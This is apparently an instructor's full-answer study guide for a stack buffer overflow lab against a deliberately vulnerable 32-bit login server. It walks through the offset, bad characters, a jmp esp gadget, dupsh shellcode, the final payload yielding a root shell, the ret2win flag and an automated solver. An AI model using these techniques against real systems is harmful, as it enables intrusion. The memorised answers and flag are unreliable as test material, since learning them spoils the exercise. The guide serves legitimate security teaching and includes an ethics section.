# Week 10 Study Guide — Exploit Development: Stack Buffer Overflow (full answers)

## 1. What this lab is

`vuln-server.c` is an intentionally vulnerable 32-bit x86 TCP login service.
It reads a password into a fixed stack buffer using **`strcpy()`**, which does
not check length:

```c
char buf[64];
strcpy(buf, g_input);      // anything past 64 bytes overflows onto the stack
```

The saved return address (`EIP`) sits just above the buffer. By sending more
data than the buffer can hold you overwrite saved `EBP`/`EIP` and control where
the program returns. The target is compiled with all modern protections off:

| Protection | State | Compile flag / mechanism | Effect if enabled |
|---|---|---|---|
| Stack canary | OFF | `-fno-stack-protector` | would detect overwrite before return and abort |
| NX / DEP | OFF (stack executable) | `-z execstack` | would block shellcode on stack → need ret2libc/ROP |
| PIE | OFF (fixed addresses) | `-no-pie` | would randomise code/gadget/function addresses |
| ASLR | OFF per-process | `setarch i386 -R`, `seccomp:unconfined` | would randomise libc/stack addresses |

> Unlike older versions of this lab, ASLR is disabled **only for the `/vuln`
> process** via `setarch -R`; the container is **not** privileged and the host
> `/proc/sys/kernel/randomize_va_space` is never changed. The target is pinned
> to `linux/amd64` (32-bit x86 binary); on Apple Silicon it runs under
> emulation. Rootless Podman works.

### Network and launch
- Target: **`172.25.0.10:4444`** (host port `localhost:24444`).
- Attacker: `week10-attacker` (`172.25.0.2`), with gdb, pwntools, ROPgadget
  and `/exploits` shared with the target. The target copies its compiled binary
  to `/exploits/vuln` on start, so you do **not** need `docker cp`.
- Start with `./start.sh` (choose 10), `LAB_WEEK=10 ./start.sh`, or
  `make run-week10`. Enter attacker with `connect` or
  `docker exec -it week10-attacker bash`.
- The target watchdog restarts `/vuln` after every crash.

## 2. Results table — full answers

| # | Finding | Answer |
|---|---|---|
| 1 | Input length that first crashes the server | **76 bytes** (`A`×76 overwrites the low byte of saved EIP with NUL; `A`×72 only reaches saved EBP; `A`×1000 certainly crashes) |
| 2 | Exact byte offset to EIP (`cyclic_find`) | **76 bytes** |
| 3 | EIP value when you send `BBBB` at offset 76 | **`0x42424242`** |
| 4 | Bad characters found (hex) | **`\x00`, `\x0a`, `\x0d`** |
| 5 | Address of the `jmp esp` gadget | **`0x080492b6`** (`jmp_esp_gadget` symbol) |
| 6 | Address of `secret_menu` (ret2win) | **`0x080492b8`** |
| 7 | Final payload size (offset + EIP + shellcode) | **76 + 4 + 58 = 138 bytes** (`shellcraft.i386.linux.dupsh(4)`) |
| 8 | `id` output from the popped shell | **`uid=0(root) gid=0(root) groups=0(root)`** |

## 3. Part 1 — See the crash (answers)

From the attacker:
```bash
python3 -c "print('A'*1000)" | nc 172.25.0.10 4444
```
Target logs (host): `docker logs --tail 30 week10-target` — you see the
connection cause a `Segmentation fault` and the watchdog restart `/vuln`.
`A`×1000 definitely crashes; the exact first crashing length depends on the
NUL terminator: the buffer starts at `ebp-0x48` and the saved return address is
at `ebp+4`, so the overwrite reaches EIP at **offset 76**. Sending 76 bytes
writes a NUL over the first byte of saved EIP, corrupting the return address;
sending offset+`BBBB` makes EIP exactly `0x42424242`.
**Circle answer:** the server **crashed** (process segfaults, watchdog restarts).

## 4. Part 2 — Find the offset with a cyclic pattern (answers)

Attach gdb inside the target:
```bash
docker exec -it week10-target bash
gdb -q -p "$(pgrep -x vuln)"
(gdb) c
```
From the attacker send a cyclic pattern as the password:
```bash
python3 -c "from pwn import *; context(arch='i386'); p=remote('172.25.0.10',4444); p.recvuntil(b'Username:'); p.sendline(b'x'); p.recvuntil(b'Password:'); p.sendline(cyclic(200)); import time; time.sleep(1)"
```
GDB stops on SIGSEGV; in gdb:
```gdb
(gdb) info registers eip
```
For the 200-byte cyclic pattern the EIP value is a De Bruijn offset (for
example `0x6161616a` was the old binary's example; the exact value depends on
offset; what matters is its offset). Convert on attacker:
```bash
python3 -c "from pwn import *; print(cyclic_find(0x6161616a))"
# -> 76 (with the cyclic pattern; the pattern bytes at offset 76 are what land in EIP)
```
**Exact offset to EIP = 76 bytes.** (With the compile flags above, buffer slot
`buf` is at `ebp-0x48`; saved EBP is 4 bytes at offset 72, saved EIP at offset
76.) Quit gdb (`quit`) and let the watchdog restart `/vuln`.

## 5. Part 3 — Confirm EIP control (answers)

Set `OFFSET = 76`; send `A`×76 + `BBBB` while gdb is attached (attach before
sending, `c`). In gdb:
```gdb
(gdb) info registers eip
```
**Answer:** EIP = **`0x42424242`** — you fully control the return address.
(`A`×76 + `p32(0x42424242)`.)

## 6. Part 4 — Bad characters (answers)

`strcpy()` stops at **`\x00`**; `recv_line()` stops at `\n` and trims at
`\r\n` via `strcspn(dst,"\r\n")`, so **`\x0a`** and **`\x0d`** truncate the
payload too. Send every byte `0x01..0xff` after the EIP slot and compare with
memory in gdb (`x/256xb $esp-256`); any missing/changed/truncating byte is
bad.

**Bad characters found: `\x00  \x0a  \x0d`.** The pwntools i386 `dupsh(4)`
shellcode used here avoids all three (verified by the solver; if you ever get
bad chars in shellcode, encode it or choose another payload).

## 7. Part 5 — Choose the technique (answers)

NX is **OFF**, so the clean classic route is **`jmp esp` + shellcode**:

1. `/exploits/vuln` is already shared (no copy step needed). List the gadget:
   ```bash
   ROPgadget --binary /exploits/vuln | grep ': jmp esp'
   # 0x080492b6 : jmp esp
   ```
   This binary intentionally includes the tiny `jmp_esp_gadget` (`jmp *%esp`)
   so the classic technique is stable with current gcc/glibc.
2. **`jmp esp` address = `0x080492b6`**.
3. Generate socket-bound shellcode with no bad chars. **Important:** the
   accepted client socket is **fd 4** in the target (0–2 standard, 3 listening
   socket, 4 client connection). The plain `shellcraft.i386.linux.sh()` starts a
   shell on the container's stdin/stdout, *not* on your TCP socket — you need
   `dupsh(4)` to `dup2` the socket onto stdin/stdout/stderr before `execve`:
   ```bash
   python3 -c "from pwn import *; context.update(arch='i386', os='linux'); sc=asm(shellcraft.i386.linux.dupsh(4)); print('len',len(sc)); print('bad?', [hex(b) for b in sc if b in (0,0x0a,0x0d)])"
   # len 58 ; bad? []
   ```
   **Shellcode clean?** Yes (58 bytes, no `\x00`/`\x0a`/`\x0d`). If your
   shellcode contains bad chars, encode it or choose another payload.

**Bonus — ret2win (easy mode):** because the binary is non-PIE, `secret_menu`
has a fixed address. Instead of shellcode, jump straight to it:
```bash
objdump -d /exploits/vuln | grep -A2 '<secret_menu>'
# 080492b8 <secret_menu>:
```
**`secret_menu` address = `0x080492b8`**.
`secret_menu()` now takes **no argument** and uses the stored current client
socket `g_client`, so `padding + p32(secret_menu)` prints the flag directly over
the connection (fixed from the old `secret_menu(int c)` signature that failed
when jumped to directly).
**Ret2win flag:** `BOF{w3lc0me_t0_th3_s3cr3t_m3nu}`.
**Simpler payload:** `b"A"*76 + p32(0x080492b8)`.

## 8. Part 6 — Pop a shell (answers)

The lab ships a complete reference exploit `/exploits/exploit.py`:
```bash
cd /exploits
python3 exploit.py              # OFFSET=76, JMP_ESP=0x080492b6, shellcode
python3 exploit.py --ret2win    # jumps to secret_menu @ 0x080492b8
```
The shellcode exploit builds:
`b"A"*76 + p32(0x080492b6) + asm(shellcraft.i386.linux.dupsh(4))`.
When EIP returns into `jmp esp`, `ESP` points just past the return address, at
the shellcode; `jmp esp` executes it. `dupsh(4)` redirects the client socket to
stdin/stdout/stderr and execs `/bin/sh`; you get a shell as root in the target
container. Run:
```bash
id          # uid=0(root) gid=0(root) groups=0(root)
uname -a    # Linux target ... i686 GNU/Linux
```
**`id` output:** `uid=0(root) gid=0(root) groups=0(root)`.
**Final payload size:** offset 76 + EIP 4 + shellcode 58 = **138 bytes**.
**Checklist answers:** all five boxes can be checked: crash confirmed, offset 76
found, EIP=`0x42424242` confirmed, bad chars found (`\x00\x0a\x0d`), shell
obtained and `id` run.

## 9. Why protections matter (exam table)
| Protection | What it does | If ON, our exploit would… |
|---|---|---|
| Stack canary | random value between locals and saved return address, checked before `ret` | crash before our address is used; need leak/brute canary first |
| NX / DEP | marks stack non-executable | block on-stack shellcode; use ret2libc / ROP chain instead of jmp esp |
| ASLR | randomises stack/libc/binary base per process | randomise libc/gadget addresses; need an info leak or leak-free relative gadget |
| PIE | randomises binary's own base | move our `jmp esp`/`secret_menu` addresses; need a binary-base leak |

Modern binaries ship with all four on (plus RELRO/Fortify). Each raises cost,
not impossibility — real exploits chain info leaks + ROP to defeat them. This
lab disables them so you learn the core primitive first.

## 10. Part 7 — Ethics (answers)
| Scenario | OK? |
|---|---|
| Exploiting this isolated lab container | **OK** |
| Reporting a buffer overflow found in a bug-bounty program | **OK** (within program scope) |
| Running this exploit against your organization's login portal "to check" | **NOT OK** without written authorization |
| Using this to win a CTF challenge | **OK** (CTF authorization) |
| Selling a working exploit for a real product to strangers online | **NOT OK** (enables harm, likely illegal) |
| Re-testing a client's app after the engagement contract ended | **NOT OK** (no authorization after window) |

**When is it legal to run an exploit like this?** **B and C** — only after
written authorization defines scope, and only against in-scope systems during
the agreed window. Scope matters especially for memory-corruption bugs because
a crash/DoS or code execution can affect availability/data; written scope and
rules of engagement protect you and the client, and evidence must stay in
scope.

## 11. Quick quiz — answers
1. **B** — `strcpy` copies until NUL with no length check.
2. **B** — saved return address is just above the local buffer on the stack.
3. **B** — a cyclic (De Bruijn) pattern finds the exact offset to EIP.
4. **B** — `\x00` is bad because `strcpy()` stops copying at NUL.
5. **B** — with NX ON you could not execute shellcode placed on the stack.
6. **B** — a `jmp esp` gadget redirects EIP to shellcode right after the return
   address.
7. **False** — with all protections ON buffer overflows are harder, not
   impossible (info leaks + ROP/kernel/other surfaces).

## 12. Automated answer extraction
```bash
./scripts/solve-labs 10
```
The solver waits for `/exploits/vuln` + the service, derives offset/gadget/
`secret_menu` addresses, runs the ret2win payload and extracts
`BOF{w3lc0me_t0_th3_s3cr3t_m3nu}`, builds shellcode, delivers the jmp-esp
payload, runs `id`/`uname -a`, and writes `answers/week10.json`.
